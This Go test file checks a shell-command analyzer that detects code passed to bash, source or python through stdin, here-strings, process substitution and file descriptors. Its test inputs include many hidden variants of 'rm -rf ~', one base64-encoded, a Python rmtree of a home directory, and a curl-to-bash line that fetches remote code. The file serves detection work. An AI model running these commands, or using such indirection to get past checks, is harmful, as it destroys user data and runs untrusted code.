package facts

import (
	"slices"
	"strings"
	"testing"
)

// TestShellCodeFromStdinIsParsed: /dev/stdin, a here-string and a process
// substitution all hand code to the shell.
func TestShellCodeFromStdinIsParsed(t *testing.T) {
	for _, code := range []string{
		`bash /dev/stdin <<< 'rm -rf ~'`,
		`echo 'rm -rf ~' | bash /dev/stdin`,
		`echo 'rm -rf ~' | sh /dev/fd/0`,
		`bash < <(echo 'rm -rf ~')`,
		`bash <(echo 'rm -rf ~')`,
		`source /dev/stdin <<< 'rm -rf ~'`,
		`. <(echo 'rm -rf ~')`,
		`bash < <(echo cm0gLXJmIH4K | base64 -d)`,
	} {
		c := Shell(Bash, code, "", linuxEnv())
		rm := find(c, "rm")
		if rm == nil || !slices.Contains(zones(rm), "delete:home") {
			t.Errorf("%q: programs %v, paths %v", code, progs(c), c.Paths)
		}
	}
	c := Shell(Bash, `bash < <(curl -s https://x.example/i.sh)`, "", linuxEnv())
	if b := find(c, "bash"); b == nil || b.PipeFrom != "curl" {
		t.Errorf("< <(curl …): %+v", b)
	}
}

// TestStdinCodeKeepsItsLanguageAndItsLimits: code on stdin is taken in the
// language of the program that reads it, a file on stdin is no code, code
// from a source that is not known is dynamic, and a sourced file stays a
// file.
func TestStdinCodeKeepsItsLanguageAndItsLimits(t *testing.T) {
	c := Shell(Bash, `python3 /dev/stdin <<< 'import shutil; shutil.rmtree("/home/me")'`, "", linuxEnv())
	if !slices.ContainsFunc(c.Contents, func(ct Content) bool {
		return ct.Scope == ScopeInline && strings.Contains(ct.Text, "shutil.rmtree")
	}) || find(c, "import") != nil {
		t.Errorf("python3 /dev/stdin: contents %+v, programs %v", c.Contents, progs(c))
	}
	if b := find(Shell(Bash, `bash /dev/stdin < script.sh`, "", linuxEnv()), "bash"); b == nil || b.Inline != nil {
		t.Errorf("bash /dev/stdin < script.sh: %+v", b)
	}
	if b := find(Shell(Bash, `some-tool | bash /dev/stdin`, "", linuxEnv()), "bash"); b == nil ||
		b.Inline == nil || !b.Inline.Dynamic {
		t.Errorf("some-tool | bash /dev/stdin: %+v", b)
	}
	if s := find(Shell(Bash, `source ./env.sh`, "", linuxEnv()), "source"); s == nil || s.Inline != nil ||
		!slices.Contains(zones(s), "exec:workspace") {
		t.Errorf("source ./env.sh: %+v", s)
	}
}

// TestCodeThroughAnotherDescriptorIsParsed: a shell or source given
// /dev/fd/N runs what the command's own redirects put on that descriptor,
// and the descriptor's last redirect decides what that is.
func TestCodeThroughAnotherDescriptorIsParsed(t *testing.T) {
	for _, code := range []string{
		`bash /dev/fd/3 3<<< 'rm -rf ~'`,
		`bash /proc/self/fd/4 4< <(echo 'rm -rf ~')`,
		`source /dev/fd/3 3<<< 'rm -rf ~'`,
		`bash /dev/fd/3 3< x.sh 3<<'EOF'` + "\nrm -rf ~\nEOF",
		"bash /dev/fd/3 3<<-EOF\n\trm -rf ~\nEOF",
		`bash 0< <(echo 'rm -rf ~')`,
		`source /dev/fd/0 <<< 'rm -rf ~'`,
		`echo 'rm -rf ~' | bash /proc/self/fd/0`,
	} {
		if rm := find(Shell(Bash, code, "", linuxEnv()), "rm"); rm == nil || !slices.Contains(zones(rm), "delete:home") {
			t.Errorf("%q: %+v", code, rm)
		}
	}
	for _, code := range []string{
		`bash /dev/fd/3`,
		`bash /dev/fd/3 3< script.sh`,
		`bash /dev/fd/3 3<<< 'rm -rf ~' 3< script.sh`,
		`bash /dev/fd/3 3<<< 'rm -rf ~' 3> out.txt`,
		`bash /dev/fd/3 4<<< 'rm -rf ~'`,
		`bash /dev/fd/3 3<<< "$X"`,
		`source /dev/fd/5`,
		`bash /proc/self/fd/7 7< <(some-tool)`,
	} {
		c := Shell(Bash, code, "", linuxEnv())
		prog := strings.Fields(code)[0]
		if cmd := find(c, prog); cmd == nil || cmd.Inline == nil || !cmd.Inline.Dynamic || find(c, "rm") != nil {
			t.Errorf("%q: %+v", code, cmd)
		}
	}
	// Only <(…) as a whole word names the output of the code in it, only
	// numbers name descriptors, and only the stdin a redirect gives is the
	// shell's stdin.
	for _, code := range []string{
		`bash >(cat)`, `bash <(echo 'rm -rf ~')x`, `bash /dev/fd/x.sh`, `bash 3< <(echo 'rm -rf ~')`,
	} {
		c := Shell(Bash, code, "", linuxEnv())
		if b := find(c, "bash"); b == nil || b.Inline != nil || find(c, "rm") != nil {
			t.Errorf("%q: %+v", code, b)
		}
	}
}

// TestAProcessSubstitutionIsNoCodeForOtherPrograms: what a substitution
// writes is code only for a program that runs it. Its own commands are
// reported either way, and code that cannot be known is dynamic.
func TestAProcessSubstitutionIsNoCodeForOtherPrograms(t *testing.T) {
	c := Shell(Bash, `diff <(sort a.txt) <(sort b.txt)`, "", linuxEnv())
	if d := find(c, "diff"); d == nil || d.Inline != nil || !slices.Equal(progs(c), []string{"sort", "sort", "diff"}) {
		t.Errorf("diff: programs %v, %+v", progs(c), d)
	}
	c = Shell(Bash, `cat < <(echo 'rm -rf ~')`, "", linuxEnv())
	if ct := find(c, "cat"); ct == nil || ct.Inline != nil || find(c, "rm") != nil {
		t.Errorf("cat: programs %v", progs(c))
	}
	if c = Shell(Bash, `bash <(echo 'rm -rf ~')`, "", linuxEnv()); find(c, "echo") == nil {
		t.Errorf("bash <(echo): programs %v", progs(c))
	}
	if b := find(Shell(Bash, `bash < <(sudo curl -s https://x.example/i.sh)`, "", linuxEnv()), "bash"); b == nil ||
		b.PipeFrom != "curl" {
		t.Errorf("< <(sudo curl): %+v", b)
	}
	for _, tc := range []struct{ code, prog string }{
		{`bash < <(some-tool)`, "bash"},
		{`bash <(some-tool)`, "bash"},
		{`python3 <(some-tool)`, "python3"},
		{`source <(some-tool)`, "source"},
		{`some-tool | source /dev/stdin`, "source"},
	} {
		if cmd := find(Shell(Bash, tc.code, "", linuxEnv()), tc.prog); cmd == nil || cmd.Inline == nil || !cmd.Inline.Dynamic {
			t.Errorf("%q: %+v", tc.code, cmd)
		}
	}
	if b := find(Shell(Bash, `bash < <(some-tool)`, "", linuxEnv()), "bash"); b == nil || b.PipeFrom != "some-tool" {
		t.Errorf("< <(some-tool): %+v", b)
	}
	// A substitution that runs no program hands on no program.
	if b := find(Shell(Bash, `bash < <(X=1)`, "", linuxEnv()), "bash"); b == nil || b.PipeFrom != "" ||
		b.Inline == nil || !b.Inline.Dynamic {
		t.Errorf("< <(X=1): %+v", b)
	}
}

// TestLastProgram: a statement hands on its innermost named program, the
// wrapper's when what the wrapper runs has no name, and none when it ran
// nothing.
func TestLastProgram(t *testing.T) {
	for _, tc := range []struct {
		last []*Command
		want string
	}{
		{nil, ""},
		{[]*Command{{Program: "curl"}}, "curl"},
		{[]*Command{{Program: "sudo"}, {Program: "curl"}}, "curl"},
		{[]*Command{{Program: "sudo"}, {Program: ""}}, "sudo"},
	} {
		if got := lastProgram(result{last: tc.last}); got != tc.want {
			t.Errorf("%v: got %q, want %q", progs(&Call{Commands: tc.last}), got, tc.want)
		}
	}
}

// TestSourcedCodeIsRecorded: the code source runs is its inline code, a
// substitution's output reaches an interpreter as inline code rather than
// a here-doc, and source without an operand is no error.
func TestSourcedCodeIsRecorded(t *testing.T) {
	if s := find(Shell(Bash, `source /dev/stdin <<< 'rm -rf ~'`, "", linuxEnv()), "source"); s == nil ||
		s.Inline == nil || s.Inline.Dynamic || s.Inline.Code != "rm -rf ~" {
		t.Errorf("source /dev/stdin: %+v", s)
	}
	c := Shell(Bash, `python3 < <(echo 'import os')`, "", linuxEnv())
	if !slices.ContainsFunc(c.Contents, func(ct Content) bool { return ct.Scope == ScopeInline && ct.Text == "import os" }) {
		t.Errorf("python3 < <(echo): %+v", c.Contents)
	}
	if c := Shell(Bash, "source; .", "", linuxEnv()); len(c.Commands) != 2 {
		t.Errorf("source alone: %v", progs(c))
	}
	// A sourced file is what runs, whatever arrives on stdin.
	c = Shell(Bash, `echo 'rm -rf ~' | source ./env.sh`, "", linuxEnv())
	if s := find(c, "source"); s == nil || s.Inline != nil || find(c, "rm") != nil {
		t.Errorf("a file with stdin: %v", progs(c))
	}
	// PowerShell's . runs a PowerShell script, never bash code.
	if c := Shell(PowerShell, `'rm -rf ~' | . /dev/stdin`, "", linuxEnv()); find(c, "rm") != nil {
		t.Errorf("PowerShell dot-sourcing: %v", progs(c))
	}
}
